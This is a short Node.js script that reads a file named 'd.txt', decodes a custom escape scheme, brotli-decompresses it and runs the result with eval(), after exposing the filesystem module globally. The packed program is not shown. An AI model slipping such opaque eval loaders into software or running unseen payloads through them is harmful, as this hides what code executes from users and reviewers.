import fs from "node:fs";
globalThis.f = fs;
import { brotliDecompressSync } from "node:zlib";

const payload = fs.readFileSync(new URL("./d.txt", import.meta.url), "latin1");
const decoded = payload.replace(/\x0b./g, pair => pair === "\x0b@" ? "\n" : "\x0b");
const program = brotliDecompressSync(Buffer.from(decoded, "latin1"));
eval(program.toString());
